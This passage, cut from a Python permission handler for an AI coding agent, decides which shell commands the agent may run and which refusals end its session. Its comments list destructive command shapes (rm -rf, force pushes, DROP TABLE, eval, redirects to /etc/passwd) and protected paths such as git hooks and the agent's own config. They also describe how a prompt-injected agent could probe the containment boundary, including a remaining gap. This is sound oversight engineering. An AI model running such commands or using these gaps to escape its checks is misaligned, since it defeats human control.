    # escapes) and the control-plane denylist for this named write-kind. Either
    # layer alone would already refuse an out-of-worktree target; neither one
    # is "the broken cpp#155 veto" being relied upon, because cpp#155's gap is
    # specifically about write-kinds `_segment_write_kind` does not classify,
    # and `git show >` is not one of them.
    pd = evaluate(policy, tool_name, tool_input)
    if pd.decision == "allow" and pd.rule_id == "bash-git-show-redirect":
        return True

    # `bash-sed-range-extract-3178` (cpp#325) — second sanctioned exception to
    # the wholesale `>` veto, in the same place and order as
    # `bash-git-show-redirect`: after the substitution / heredoc / here-string
    # / bare-`&` vetoes above. Its anchored YAML regex admits exactly
    # `sed -n '<N>,<M>p' skills/bundled/_shared/test-dispatch-lib.sh >[>]
    # skills/bundled/_shared/tests/test_dispatch_lib_<nom>.sh`, space-separated
    # only (no `\s`, so no newline), so no second command can ride it. The
    # target is ALSO re-validated at the admission point: `_segment_write_kind`
    # classifies the segment `bash-redirect`, so `_destination_veto_reason`
    # resolves it (symlink-aware worktree containment + control plane) in
    # `create_permission_handler`. The target sits on the control plane
    # (`skills/bundled/`), so it passes there only through the single
    # ratified exception `_CPP325_RANGE_EXTRACT_TARGET_RE`, coupled to this
    # same rule_id. Fails CLOSED on rename or removal.
    #
    # SOLE CONSUMER: senara-solutions/mika#3178 (the verbatim split of the
    # dispatch-lib test aggregate, decision D1(a)). REMOVAL CONDITION: remove
    # this branch together with the YAML rule when mika#3178 is closed; a
    # dormant claude-pilot ticket opened with cpp#325's PR tracks it.
    if pd.decision == "allow" and pd.rule_id == "bash-sed-range-extract-3178":
        return True

    # `bash-sed-range-extract-3178-fixtures` (cpp#328) — the bounded widening
    # of the branch above, same place, same order, same reasoning: its
    # anchored YAML regex admits exactly `sed -n '<N>,<M>p' <aggregate> >>
    # skills/bundled/_shared/tests/lib-dispatch-lib-<nom>-fixtures.sh`, in
    # APPEND only (`>` is not in the pattern), space-separated only. The
    # target passes the control plane (cpp#42) only through the paired
    # `_CPP328_FIXTURES_*` entry of the exception, coupled to this rule_id.
    # SOLE CONSUMER: senara-solutions/mika#3178. REMOVAL CONDITION: removed
    # together with the cpp#325 branch above, when mika#3178 is closed
    # (dormant claude-pilot#326).
    if (
        pd.decision == "allow"
        and pd.rule_id == "bash-sed-range-extract-3178-fixtures"
    ):
        return True

    # `bash-for-loop-safe-body` (cpp#92) — sanctioned exception to chain-safe's
    # segment split, mirroring `bash-git-show-redirect`. The rule's YAML regex
    # constrains the ENTIRE command shape (anchored `^for … done$`, enumerated
    # body command, arg charset excludes `;`/`|`/`&`/backtick/`$`/`>`, in-list
    # charset excludes `$`/backtick), so no chained danger can ride any layer
    # of the compound. Splitting on the internal `;` between `in`/`do`/`done`
    # would incorrectly veto — the split segments (`for x in y`, `do echo`,
    # `done`) are each individually not tier1-safe and not policy-allow, so
    # chain-safe would deny a shape the tight rule already provably vetted.
    # The rule_id coupling fails CLOSED — if the YAML rule is renamed or
    # dropped, this never fires and the command routes through the broader
    # `bash-for-loop-orientation` rule where chain-safe DOES split (typically
    # denying — which is the pre-cpp#92 60%-throughput-loss failure mode this
    # exception is designed to close). See cpp#92 for the founding evidence
    # (mika-platform PUSH FORT diagnostic 2026-07-28, rupture A).
    if pd.decision == "allow" and pd.rule_id == "bash-for-loop-safe-body":
        return True

    # `bash-explore-script-fallback` (cpp#100) — sanctioned exception mirroring
    # `bash-git-show-redirect` (cpp#35) and `bash-for-loop-safe-body` (cpp#92).
    # The rule's YAML pattern anchors the ENTIRE compound: `^cat <path>
    # [2>/dev/null] [| head -N] ; echo "<literal>" ; ./scripts/<name>
    # [<quoted-args>] [2>/dev/null] [|| echo "<literal>"]$`, charset-restricted
    # quoted args exclude chain metachars (`;`/`|`/`&`/backtick/`$`/`<`/`>`/`\`),
    # so no dangerous tail can ride any layer of the compound. Chain-safe honors
    # the rule_id without splitting on `;`/`||`.
    # Founding evidence: mika-spirit task 1a4244b6 halted 2026-08-03T08:02:14Z
    # (5-day mika-platform loop stall, groom-stage substrate block).
    # The rule_id coupling fails CLOSED — if the YAML rule is renamed or
    # dropped, this never fires and dispatch reverts to the compound-split
    # veto (safe direction).
    if pd.decision == "allow" and pd.rule_id == "bash-explore-script-fallback":
        return True

    # Read-only `for`-loop pipeline (cpp#151 volet A) — sanctioned exception in
    # the same family as the three above, but keyed on the COMMAND SHAPE rather
    # than on a rule_id. The shape has no rule of its own to name: the refusal
    # that founded it arrived under `bash-grep`, because ``\sgrep\s`` matches
    # ` grep ` inside a loop body and claims the rule_id first (`policy.evaluate`
    # is first-match-wins). Keying on `bash-grep` would be wrong twice over — it
    # would fire for commands that merely mention grep, and it would miss the
    # same loop written without grep. `_is_sanctioned_readonly_for_loop` proves
    # the whole command instead, fully anchored.
    #
    # The `pd.decision == "allow"` guard is load-bearing, not decoration: it
    # keeps an explicit `deny` rule (`gh-issue-create-deny`) authoritative. The
    # shape check runs AFTER the substitution / heredoc / bare-`&` vetoes above
    # (and after allowlisted `$(…)` redaction), which is what makes a `$` inside
    # the loop provably a bare parameter expansion.
    #
    # Fails CLOSED: if the helper stops matching, the command routes to the
    # segment split below, which vetoes on `do <body>` / `done` — the pre-cpp#151
    # behaviour that killed three pilot sessions, but the safe direction.
    if pd.decision == "allow" and _is_sanctioned_readonly_for_loop(command):
        return True

    segments = _split_compound_command(command)
    if not segments:
        return False
    for seg in segments:
        if is_safe_bash_command(seg):
            continue
        pd = evaluate(policy, tool_name, {"command": seg})
        # A git read subcommand is honored only in a read form: the
        # `bash-git-readonly` pattern does not read past the subcommand.
        if (
            pd.decision == "allow"
            and not is_tier3_dangerous(seg)
            and not git_read_overreaches(seg)
        ):
            continue
        return False
    return True


# ── Denial lethality (cpp#128) ────────────────────────────────────────────────
#
# A policy refusal has two independent properties: the DECISION (the command is
# refused and never executed) and the LETHALITY (whether the SDK agent loop is
# aborted along with it). cpp#20 joint 2 fused them: every denial returned
# `interrupt=True`, so any refusal killed the session.
#
# Measured on the 60 most recent pilot sessions (cpp#128 body,
# `/var/log/claude-pilot/*.stderr`): 11 sessions carried a `[policy:deny]`, 11
# ended in `error_during_execution`, and they were the SAME 11 — the tool-call
# counts of the eleven were 22, 5, 5, 4, 4, 3, 3, 2, 2, 2, 1, with no zero among
# them. Every session that did any work was killed by this path. The refused
# shapes were not dangerous commands but the ordinary probe idiom
# `echo "label"; command`, each tripping a different rule id.
#
# This helper splits the two properties back apart. The decision is untouched:
# nothing below turns a deny into an allow, and no rule is widened. Only the
# lethality is narrowed, to the two classes that genuinely warrant ending the
# run (cpp#128 option B):
#
#   * `_destination_veto_reason` — worktree containment / control-plane
#     denylist (cpp#38, cpp#42). Terminal at its own call site, and ALSO
#     consulted by this helper so the containment boundary is terminal on
#     every denial route, not only on the one that happened to match a
#     write-capable allow rule. cpp#323 (form A, operator decision of
#     2026-12-01, lethality only) draws the frontier on both routes alike:
#     OUTSIDE the worktree, or not provably contained, is terminal; a veto
#     whose every vetoed destination is IN the worktree and on the control
#     plane is survivable — still refused, the session goes on. Decided over
#     all write segments by `_dest_veto_is_contained_control_plane_only`,
#     never on the first reason's text. Without that second check the boundary degrades
#     from a one-shot tripwire into a probing oracle: `mkdir -p /outside/x`
#     matches `bash-mkdir`, reaches the veto at its own call site and halts,
#     while `echo "go"; mkdir -p /outside/x` fails chain-safety, never reaches
#     that call site, and would otherwise let a prompt-injected pilot keep
#     guessing spellings once per turn for the rest of its budget.
#     Coverage was originally exactly `_segment_write_kind`'s: `mkdir`, `cp`/
#     `mv`, and `git show >`. cpp#155 closed the gap this bullet used to name
#     ("a write verb it does not classify … is still REFUSED but non-
#     terminally") for shell REDIRECTS specifically: `_segment_write_kind` now
#     also classifies any other verb's real file-target redirect (`>`, `>>`,
#     `N>`, `N>>`, `&>`, `&>>`) as write-kind `bash-redirect`, so `echo`/`cat`/
#     `tee`/… redirecting to a system path now reach `_destination_veto_reason`
#     too, not only the pre-existing `_redirect_destination_veto_reason` fallback
#     below. A write verb with NO redirect and no dedicated case above (a bare
#     `touch /outside/x`, which writes via its own argument, not a shell
#     redirect) is still outside this coverage and stays non-terminal — that
#     residual gap is unchanged by cpp#155 and remains open.
#     `_destination_veto_reason` itself carries one narrow, named exception to
#     its containment check — a `mkdir` under `/tmp` (cpp#143, see the block
#     above that function) — so this bullet's "matches `bash-mkdir`, halts" is
#     no longer true for `/tmp` specifically; it is unchanged for every other
#     out-of-worktree target.
#   * tier3-dangerous Bash — the codebase's own name for a genuinely dangerous
#     command. `is_tier3_dangerous` is a whole-string `re.search`, so a
#     dangerous tail chained onto an allowed prefix (`mkdir x && rm -rf /tmp/y`)
#     is still caught here and still terminal. cpp#130 narrows ONLY the lethality
#     arm of this class: the gate uses `is_tier3_dangerous_for_lethality`, which
#     drops a redirect to the inert /dev/null sink (`grep … >/dev/null`) before
#     the pattern check. Such a command stays REFUSED (the tier1 path still calls
#     the unnarrowed `is_tier3_dangerous`) but non-terminally — nothing is
#     written, so it is the two-character life-or-death gap #130 describes, not a
#     dangerous write. cpp#154 widened the same exemption to a CONTAINED working
#     file — a target under `/tmp/` or relative to the worktree — for the same
#     reason and by the same lexical mechanism. A target outside `/tmp` and
#     outside the worktree (`> /etc/passwd`, `> ../x`, `> ~/x`) or a dangerous
#     verb chained alongside the redirect is untouched and stays terminal; so is
#     a redirect onto the control plane or through a symlink out of the
#     worktree, re-armed by `_redirect_destination_veto_reason` below because
#     the lexical test is cwd-free and structurally cannot see either.
#
# Both are Bash-shaped notions. A denial for any other tool is non-terminal.
#
# Everything else comes back to the model as a `tool_result` error it can adapt
# to — the open class `tier1.py`'s prevention hint named ("that class closes
# only when cpp#20 joint 2's contract is revised to distinguish adaptation from
# fabrication", mika#1410).
#
# NOT corroboration: `policies/permissions.yaml:147` claims broader shapes
# "route to relay". They do not, and did not before this change either — the
# relay block below is reachable only under MIKA_PILOT_POLICY_DISABLED=1. That
# comment is wrong in both worlds; it is named here so the next reader does not
# mistake it for a description of this behavior.
#
# The counter-reason recorded at cpp#20 joint 2 — that a non-terminal denial
# "surfaces the denial as a tool_result error the LLM can fabricate around" —
# does not depend on `interrupt=True`. A refusal loop IS bounded, and ends
# honestly with a terminal `ResultJson`. But be precise about what bounds it,
# because three of the four session guardrails structurally cannot:
#
#   * `maxTurns=200` (`types.py:42`) — the real bound. SDK-native; ends the run
#     with `error_max_turns`, a genuine ResultMessage.
#   * `stallThreshold=5` — does NOT fire. `guardrails.py` resets
#     `_consecutive_stall_turns = 0` on any turn with `has_tool_use`, and a
#     refused call is still a tool use.
#   * `emptyResponseThreshold=5` — same reset; a refusal loop produces content.
#   * `idleTimeoutMs=300_000` — rearmed by turn boundaries and content-bearing
#     stream events; a busy loop keeps it alive.
#
# The first three detect a SILENT or degenerate session, not a busy-but-fruitless
# one. `maxTurns` carries this alone, and `--no-guardrails` / `--stall-threshold 0`
# (`cli.py`) can zero the other three but not it. A pilot that adapts to a
# refusal is not a dishonest pilot; a pilot that never stops would be, and
# `maxTurns` is what actually stands in the way.
#
# cpp#205 (mika#1686 generalization, Prime + Vincent ratified "Oui. A",
# 2026-09-26): the shape below was ALREADY "default False, terminal only on
# an enumerated True-path" — cpp#128 built it that way from the start. What
# cpp#205 changes is which True-paths are trusted. Audited (full truth table
# in `docs/plans/2026-09-26-…-fix-205-default-survivable-lethality-plan.md`):
#
#   * `is_tier3_dangerous_for_lethality` — RETARGETED. Its final pattern match
#     no longer includes `TIER3_PATTERNS`' own trailing generic bare-`>`/`>>`
#     catch-all (deferred to the two destination-veto calls below, which can
#     actually prove a redirect target safe or unsafe against `cwd` — that
#     entry could not, and measurably over-refused an absolute-but-in-worktree
#     redirect target for ANY verb, the mika#1719/cpp#176 shape generalized
#     beyond the four write-kinds cpp#176 already fixed). It gained the new,
#     narrowly-enumerated verb set `tier1._PROVEN_DANGEROUS_VERB_PATTERNS_
#     CPP205` (`chmod -R`/`chown -R`/`dd`/`mkfs`/`truncate`/fork-bomb) — verbs
#     whose blast radius matches `rm -rf` but that never matched any
#     `TIER3_PATTERNS` entry and were measurably ALREADY non-terminal, an
#     under-terminal gap this closes on purpose. See `tier1.py`'s
#     `_TIER3_VERB_PATTERNS_FOR_LETHALITY` / `_PROVEN_DANGEROUS_VERB_PATTERNS_
#     CPP205` block comments for the full reasoning and the audit measurement.
#   * `_redirect_destination_veto_reason` and `_destination_veto_reason(...,
#     for_lethality=True)` — UNCHANGED. Every existing carve-out they grant
#     (cpp#143/#154/#155/#157/#176/#195/#196/#201) is preserved verbatim; they
#     are what now ALSO decides redirect-target lethality that used to be
#     decided (less precisely) by the removed catch-all.
#
# PROVEN-DANGER SET (stays terminal, case a) — the complete enumeration this
# function's True-paths reduce to after the retargeting above:
#   1. Destructive verbs regardless of target: `rm -rf`/`-fr`, `git push
#      --force`/`-f`/to main/master, `git reset --hard`, `git branch -D`,
#      `DROP TABLE`, `DELETE FROM`, `cargo publish`, `sed -i` (unless its ONLY
#      target is the inert `/dev/null` sink, cpp#203), `gh label delete/edit`,
#      `bash -c`/`sh -c`/`eval`, process substitution (`<(`/`>(`) — the
#      pre-existing `TIER3_PATTERNS` set minus its own trailing catch-all —
#      PLUS the new `chmod -R`/`chown -R`/`dd`/`mkfs`/`truncate`/fork-bomb.
#   2. A write destination (redirect, cp/mv, mkdir, git show >, sed `w`) that
#      resolves outside the worktree (cpp#38) — including the `~`/`$HOME`/
#      `${HOME}`/`$OLDPWD` respelling class (cpp#154 D3) and any other
#      disqualified or unparseable operand, all fail-closed via
#      `_destination_veto_reason`, plus a `mv` whose source escapes. A
#      destination on the control plane (cpp#42) is terminal ONLY next to such
#      an escape: when every vetoed destination of the command is contained in
#      the worktree and on the control plane, the refusal is survivable
#      (cpp#323). cpp#230: a sed `w FILE` / `W FILE` / `s///w FILE`
#      destination is judged the same way (`_sed_write_veto_reason`); a sed
#      script the reader cannot parse proves no destination and stays
#      survivable.
#   3. No parseable `command` at all (missing key or non-string value).
# Everything else — including an absolute redirect target that actually
# resolves INSIDE the worktree, and the new `_PROVEN_DANGEROUS_VERB_PATTERNS_
# CPP205` verbs' NON-recursive forms — defaults to survivable.


def _denial_is_terminal(tool_name: str, tool_input: dict[str, Any], cwd: str) -> bool:
    """Whether a policy denial must also abort the SDK agent loop (cpp#128;
    default inverted to SURVIVABLE and the proven-danger set enumerated by
    cpp#205 — see the doctrine block above this function).

    ``False`` (survivable, the DEFAULT) — the refusal is surfaced to the model
    as a ``tool_result`` error and the run continues — for every tool other
    than Bash, and for a Bash command that matches neither the proven-danger
    verb set nor a proven containment/control-plane escape.

    ``True`` (terminal) ONLY for: a Bash command matching the proven-danger
    verb set (``tier1.is_tier3_dangerous_for_lethality``, cpp#205); a Bash
    command with a vetoed write destination — including a REDIRECT target
    (cpp#154) — that escapes ``cwd`` or cannot be proven contained; and a Bash
    request that carries no parseable ``command`` at all — a missing key and a
    non-string value are the same condition and must classify the same way, so
    both fail closed. An explicitly EMPTY string is a parseable command and is
    not dangerous, so it stays non-terminal. Every other Bash denial —
    including one a syntactic classifier merely COULD NOT PARSE OR PROVE, the
    over-refusal class mika#1686 named — defaults to survivable, unconditionally,
    with no per-shape carve-out required.

    The control-plane frontier (cpp#323, form A of 2026-12-01, lethality
    only): outside the worktree is terminal; on the control plane INSIDE the
    worktree is survivable. A destination veto whose every vetoed destination
    is contained in the worktree and on the control plane (cpp#42 list) returns
    ``False``: the write stays refused, with its unchanged message, and the
    session goes on, spending the cpp#151 resume budget like any survivable
    refusal. One escaping or unprovable vetoed destination anywhere in the
    command keeps it ``True``, and so does a segment the walks cannot vouch
    for: a link creator, a ``cd``, a ``mv`` source not proven contained, or a
    writer they do not model (``tee``, ``touch``, ``install``…) that tier1 does
    not read as safe. The verdict is taken over every segment by
    ``_dest_veto_is_contained_control_plane_only``, never on the text of the
    veto reason, which names only the FIRST vetoed destination. The
    destructive verbs of rule (a) (``rm -rf .claude``, ``chmod -R … .git``)
    are decided above, by the verb, and stay terminal.

    ``_destination_veto_reason`` is defined below; it is total (``None`` for a
    non-string or empty command, segments classified structurally by their
    leading command word), so it is safe to run on an already-refused command.
    """
    if tool_name != "Bash":
        return False
    command = tool_input.get("command")
    if not isinstance(command, str):
        return True
    # cpp#130 + cpp#154: the LETHALITY gate uses the narrowed classifier, which
    # drops a redirect whose target writes nowhere (`/dev/null`) or writes a
    # lexically CONTAINED working file (`/tmp/…`, or relative). Such a command
    # stays REFUSED via the unnarrowed is_tier3_dangerous on the tier1 path; it
    # is simply not fatal on its own, because nothing is written and the model
    # can adapt. A genuinely dangerous VERB alongside the redirect stays fatal —
    # the strips remove the redirect, never the verb.
    # cpp#213: a proven-danger match whose ONLY cause is `rm`/`rmdir` segment(s)
    # pointed WHOLLY under `<cwd>/.pilot-scratch/` — dispatch's pre-created,
    # git-excluded per-run scratch dir (mika#2548) — is not, on its own, grounds
    # to end the session. This is the exact sibling of the cpp#201/#209 mktemp
    # lethality carve, applied to the rm/rmdir verb under a designated prefix.
    # `rm_confined_to_pilot_scratch` re-runs the unchanged
    # `is_tier3_dangerous_for_lethality` on the command with those confined
    # segments removed, so any OTHER proven-danger cause — a mixed operand list
    # (`rm -rf .pilot-scratch/x /etc/y`), a chained destructive verb
    # (`… && git reset --hard`), a second unconfined `rm`, a `..` escape, an
    # outbound symlink, an absolute path, or an unresolvable `cwd` — still
    # returns True here and stays terminal (fail-closed). It is only consulted
    # once the command is already proven-danger (short-circuit `and`), so the
    # common non-dangerous path never pays for the segment scan. The command
    # stays REFUSED regardless: admission is byte-identical to HEAD
    # (`is_tier3_dangerous` / `is_tier1_auto_approve` / YAML rules never call
    # this), only lethality flips. When the carve applies we fall THROUGH to the
    # redirect/destination vetoes below, which still run on the FULL command, so
    # a confined `rm` that ALSO redirects out of the worktree is re-armed there.
    # mika#2565 (case B): a proven-danger match whose ONLY cause is `sed -i`
    # substitution segment(s) editing RELATIVE files that all resolve inside the
    # worktree is not, on its own, grounds to end the session — the exact sibling
    # of the cpp#213 `rm`/`.pilot-scratch` carve, applied to the `sed -i` verb on
    # in-worktree source files. `sed_i_confined_to_worktree` re-runs the
    # unchanged `is_tier3_dangerous_for_lethality` on the command with those
    # confined segments removed, so any OTHER proven-danger cause — a mixed
    # target list, a chained destructive verb, an absolute / `$`-`~`-rooted / `..`
    # / symlink-escaping target — still returns True here and stays terminal
    # (fail-closed). Admission is byte-identical to HEAD (`is_tier3_dangerous` /
    # `is_tier1_auto_approve` / YAML rules never call this); only lethality flips,
    # so the pilot falls back to the Edit tool instead of dying. When the carve
    # applies we fall THROUGH to the redirect/destination vetoes below, which run
    # on the FULL command, so a confined `sed -i` that ALSO redirects out of the
    # worktree is re-armed there.
    # cpp#268: a proven-danger match whose ONLY cause is `rm`/`rmdir` segment(s)
    # whose EVERY operand is a variable the SAME command keeps as a live
    # `$(mktemp -d)` scratch dir (fresh `/tmp` dir by construction, cpp#201) is
    # not, on its own, grounds to end the session — the `rm` SINK sibling of the
    # cpp#201 mktemp redirect SOURCE carve, and the structural twin of the cpp#213
    # `.pilot-scratch` rm carve. `rm_targets_mktemp_scratch` re-runs the unchanged
    # `is_tier3_dangerous_for_lethality` on the command with those carved segments
    # removed, so any OTHER proven-danger cause — a mixed operand list
    # (`rm -rf "$X" /etc`), a chained destructive verb, a second unconfined `rm`,
    # a `..` escape, an ambient/unset var (`$HOME`, `$UNSET`), a command-sub
    # operand (`$(curl …)`), or a variable reassigned out of scratch before the
    # sink (`X=$(mktemp -d); X=/; rm -rf "$X"` — LAST-WINS) — still returns True
    # here and stays terminal (fail-closed). Admission is byte-identical to HEAD
    # (`is_tier3_dangerous` / `is_tier1_auto_approve` / YAML rules never call it);
    # only lethality flips, so the pilot adapts instead of dying. When the carve
    # applies we fall THROUGH to the redirect/destination vetoes below, which run
    # on the FULL command, so a carved `rm` that ALSO redirects out of the
    # worktree is re-armed there.
    if (
        is_tier3_dangerous_for_lethality(command)
        and not rm_confined_to_pilot_scratch(command, cwd)
        and not rm_targets_mktemp_scratch(command)
        and not sed_i_confined_to_worktree(command, cwd)
        and not is_readonly_waitloop_script(command)
        and not readonly_procsub_survivable(command)
    ):
        return True
    # cpp#154: the narrowing above is deliberately cwd-free and lexical (plan
    # D1), so it cannot tell `> notes.txt` from `> .git/hooks/pre-commit` or
    # from `> esc/x` where `esc` is a symlink out of the worktree. Before
    # cpp#154 the blanket `>` tier3 pattern covered all three by accident. This
    # call restores the two checks AC2 names — control plane and cwd escape —
    # for redirect targets specifically. Order mirrors `_destination_veto_reason`.
    # cpp#236: a `<`/`>` inside a quote or a command/process substitution is not
    # an outer-command redirect. The flat quote scanner desyncs on the `'"'"'`-
    # in-`$(...)` idiom (the `<email>` Co-Authored-By trailer), leaking the
    # trailer `>` into the redirect vetoes as a phantom out-of-worktree target.
    # Re-mask non-TOP-level `<`/`>` with the substitution-aware context parser
    # before the redirect/destination vetoes, ONLY when a substitution or an
    # unbalanced quote is present, so every other command is byte-identical to
    # HEAD. The verb check above already ran on the RAW command, so a dangerous
    # verb / process substitution inside `$(...)`/`<(...)` stayed terminal and
    # never reaches here; mkdir/cp/mv destination vetoes are classified by
    # leading word (unaffected by `<`/`>` masking); a real UNQUOTED outer
    # redirect (`> /etc/passwd`) is TOP-level and is never masked.
    # cpp#241: quoted heredoc bodies are masked too; see `_lethality_veto_command`.
    return _lethality_destination_verdict(command, cwd) == "terminal"


def _lethality_destination_verdict(command: str, cwd: str) -> str:
    """The destination half of ``_denial_is_terminal``'s verdict, once:
    ``"none"`` (no lethality veto), ``"control_plane_only"`` (a veto spared by
    cpp#323: survivable) or ``"terminal"``. ``_denial_is_terminal`` reads it
    after its verb check; ``_is_cpp323_survivable_veto`` reads the middle value
    to keep the refusal text identical to ``main``."""
    veto_command = _lethality_veto_command(command)
    # cpp#201: `for_lethality=True` narrows exactly one case — a redirect
    # target rooted at a variable the SAME command assigns from `mktemp`'s
    # own output (`tier1._is_mktemp_scratch_redirect_target`) is not, on its
    # own, grounds to end the session; every other veto reason (proven
    # out-of-worktree, `~`, `..`, `$HOME`/`$OLDPWD`/`$(...)`/a bare `$`, or
    # any other malformed/unrecognized operand) is unaffected and still
    # vetoes — see `tier1._is_mktemp_scratch_redirect_target`'s block comment
    # for why the cut is drawn this narrowly rather than on the mere presence
    # of `$` (a wider cut regresses the ratified `$HOME`-stays-terminal
    # invariant, cpp#154 D3 / cpp#157). The write stays refused either way —
    # this call's `False` sibling (used everywhere else
    # `_destination_veto_reason` is called) still vetoes it for the REFUSAL.
    #
    # cpp#323: a veto whose EVERY vetoed destination is contained in the
    # worktree and on the control plane is survivable — the refusal stands, the
    # session goes on. Decided over all segments by
    # `_dest_veto_is_contained_control_plane_only`, never on the text of the
    # first reason (which is the control plane's on `cp a .claude/x && cp b
    # esc/y`). Any other vetoed destination keeps the whole refusal terminal.
    if (
        _redirect_destination_veto_reason(veto_command, cwd) is None
        and _destination_veto_reason(veto_command, cwd, for_lethality=True) is None
    ):
        return "none"
    if _dest_veto_is_contained_control_plane_only(veto_command, cwd, for_lethality=True):
        return "control_plane_only"
    return "terminal"


def _lethality_veto_command(command: str) -> str:
    """The command text the lethality vetoes read (cpp#236, cpp#241): quoted,
    substituted and quoted-heredoc-body ``<``/``>`` masked out. Factored out of
    ``_denial_is_terminal`` unchanged, so ``_is_cpp323_survivable_veto`` reads
    exactly the same text as ``_denial_is_terminal``."""
    veto_command = (
        _mask_lethality_redirect_chars(command)
        if _needs_lethality_redirect_mask(command)
        else command
    )
    # cpp#241: a `<`/`>` inside a LITERAL-QUOTED heredoc BODY is DATA — bash feeds
    # the body verbatim to the reading process (no expansion), so it is never an
    # outer-command redirect. The flat vetoes do not model the heredoc body, so a
    # body `>` (`-> Vec<T>`, `if a > b:`) leaked in as a phantom out-of-worktree
    # redirect and killed pilots #2590/#1990. Blank the body `<`/`>` of any
    # QUOTED/ESCAPED-delimiter heredoc, ONLY when a `<<` marker is present (every
    # other command byte-identical to HEAD). Opener line, UNQUOTED body, and
    # UNTERMINATED heredoc are left raw — a real outer redirect and an expanded
    # `<<PY` body stay terminal. Composes after the cpp#236 substitution mask.
    if _needs_lethality_heredoc_mask(command):
        veto_command = _mask_lethality_heredoc_redirect_chars(veto_command)
    return veto_command


def _is_cpp323_survivable_veto(command: str, cwd: str) -> bool:
    """Whether ``_denial_is_terminal`` finds a lethality veto on ``command`` and
    spares it under cpp#323 alone. Used on the refusal path to keep the text
    sent to the model identical to ``main``: before cpp#323 such a refusal was
    terminal and carried ``pd.reason``, so the cpp#201 message override (which
    fires only for a survivable destination veto) must not pick it up."""
    return _lethality_destination_verdict(command, cwd) == "control_plane_only"


# ── Destination validation for write-capable structural rules (cpp#38, cpp#42) ─
#
# `_bash_allow_is_chain_safe` (above) proves a command is shape-safe and that no
# dangerous tail rides an allowed prefix. It is still a PRE-EXEC STRING FILTER:
# it cannot see the filesystem, so it cannot tell that a relative redirect/copy/
# mkdir target traverses a committed symlink out of the worktree (cpp#38), nor
# that an in-worktree target lands on the agent's own control plane (cpp#42).
#
# Those two checks are runtime-adjacent — they need the worktree root (`cwd`),
# which the policy guard does not carry. They run in the handler, at the single
# point where a Bash policy `allow` is honored (see `create_permission_handler`),
# AFTER chain-safety passes. Every write-capable structural rule reaches that
# point and nowhere else: `cp`/`mv`/`mkdir` are absent from tier1's
# `SAFE_SHELL_COMMANDS`, and `git show … > dest` is rejected by tier1's
# metacharacter/danger scan — so all three can only be approved through the
# Tier-2 policy path. One chokepoint, no per-rule duplication.

# Write-capability is classified STRUCTURALLY, by the segment's leading command
# word — NEVER by the policy `rule_id`. `policy.evaluate` is first-match-wins
# `re.search`, so a benign earlier rule shadows the write rule while bash still
# executes the write: `bash-grep`'s `\sgrep\s` matches ` grep ` ANYWHERE, so
# `cp "payload grep x" .git/hooks/post-checkout` evaluates to `rule_id=bash-grep`
# — a rule-id gate would skip it and miss the control-plane write. The whole
# command was already established as allow + chain-safe by the handler; the
# literal command shape, not the matched rule, is the source of truth for what
# bash writes (cpp#42 adversarial review).
_LEADING_CMD_RE = re.compile(r"^\s*(\S+)")
_GIT_SHOW_RE = re.compile(r"^\s*git\s+show\b")

# A `cp`/`mv` short-flag cluster whose last (arg-taking) flag is `-t`
# (target-directory): `-t`, `-rt`, `-vt`, `-rpt`, … The NEXT token is the target
# directory. The attached form (`-tDIR`) is NOT matched here — it has no separate
# next token, so it falls through to the fail-closed `None` (safe over-deny).
_CP_MV_TARGET_FLAG_RE = re.compile(r"-[A-Za-z]*t")

# Control-plane denylist (cpp#42): in-worktree destinations that, if written,
# compromise the surface that constrains the agent. Matched against the canonical
# worktree-RELATIVE resolved path (so a symlink that lands inside `.git/` etc. is
# still caught). Each entry is anchored with `(/|$)` so it matches BOTH the bare
# directory/file (`cp source .git`, `cp -t .claude x` — which write the gitdir
# pointer / into the dir) AND any path beneath it, while a sibling like top-level
# `.gitignore` still does NOT match (the char after `.git` is `i`, not `/`/end).
# Each entry carries its blast-radius rationale; broadening is evidence-gated.
_CONTROL_PLANE_PATTERNS: tuple[re.Pattern[str], ...] = (
    re.compile(r"^\.git(/|$)"),                   # hooks/config/gitdir — execute on next checkout
    re.compile(r"^\.github/workflows(/|$)"),      # run in CI with broad org-token access
    re.compile(r"^\.claude(/|$)"),                # agent's own slash commands (self-modify)
    re.compile(r"^skills/bundled(/|$)"),          # bundled skills every pilot session trusts
    re.compile(r"^crates/mika-agent/src/well_known_agents\.rs$"),  # mika agent identities
    re.compile(r"^\.mika(/|$)"),                  # ~/.mika runtime config
)

# THE RATIFIED EXCEPTIONS to the control-plane denylist above (cpp#42). The
# first was ratified by the operator on 2026-11-27 in the body of cpp#325
# (amendment, AC7 to AC10); its bounded widening, cpp#328, follows it below.
# It lives HERE, next to the list it pierces, in claude-pilot's own code: no
# file the mika loop can edit carries it.
#
# * PATH: the canonical worktree-relative resolved path must match this single
#   anchored pattern. Resolution happens first, so a symlinked `tests/` or a
#   symlinked target file that lands anywhere else (`.git/hooks/...`, the
#   aggregate, `dispatch-lib.sh`) does not match and stays refused.
# * WRITE: only a `bash-redirect` segment, and only when the policy admitted
#   the WHOLE command under `_CPP325_RANGE_EXTRACT_RULE_ID`. The rule_id is
#   passed in by the admission caller; every other caller passes none. A rename
#   or removal of the YAML rule makes the comparison fail, and the exception
#   falls with it (fail closed).
# * STILL REFUSED: any other Bash write under `skills/bundled/`, including to
#   this same directory by another form or under another rule_id, and to the
#   aggregate.
#
# SOLE CONSUMER: senara-solutions/mika#3178 (verbatim split of the dispatch-lib
# test aggregate). REMOVAL CONDITION: remove this exception together with the
# `bash-sed-range-extract-3178` rule when mika#3178 is closed; a dormant
# claude-pilot ticket opened with cpp#325's PR tracks it.
_CPP325_RANGE_EXTRACT_RULE_ID = "bash-sed-range-extract-3178"
_CPP325_RANGE_EXTRACT_TARGET_RE = re.compile(
    r"^skills/bundled/_shared/tests/test_dispatch_lib_[a-z0-9_]+\.sh$"
)
# The segment itself must ALSO have the rule's exact shape, so the rule_id
# alone never carries another redirect form through. Byte-identical to the
# YAML rule's pattern; a test pins the equality.
_CPP325_RANGE_EXTRACT_SEGMENT_RE = re.compile(
    r"^sed +-n +'[0-9]+,[0-9]+p' +skills/bundled/_shared/test-dispatch-lib\.sh"
    r" +>>? *skills/bundled/_shared/tests/test_dispatch_lib_[a-z0-9_]+\.sh *$"
)

# The bounded widening of the cpp#325 exception to the cpp#42 control-plane
# denylist (cpp#328, decision of 2026-11-27 in the body of cpp#328), for the
# same sole consumer: mika#3178
# stores the groom-gate helpers shared across families in a fixtures library
# (flight 2, PR mika#3186). Same four conditions, same place, its own pair:
#
# * PATH: the RESOLVED worktree-relative path must match
